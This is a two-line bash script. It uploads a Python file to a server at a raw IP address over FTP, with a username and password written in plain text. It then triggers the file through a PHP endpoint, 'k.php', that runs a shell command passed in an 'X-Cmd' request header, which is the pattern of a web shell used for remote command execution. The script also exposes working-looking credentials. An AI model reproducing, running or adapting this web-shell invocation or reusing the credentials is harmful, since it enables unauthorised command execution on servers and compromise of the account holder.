#!/bin/bash
set +e
curl -sk -m 30 -T pgtest3.py -u 'siva@test.maninorg.com:Manin123*' "ftp://167.235.12.115/pgtest3.py" -w 'put=%{http_code}\n'
curl -sk -m 150 -H 'Host: test.maninorg.com' -H "X-Cmd: python3 /home/maninorg/test.maninorg.com/pgtest3.py 2>&1; echo PG3DONE" "https://167.235.12.115/k.php"
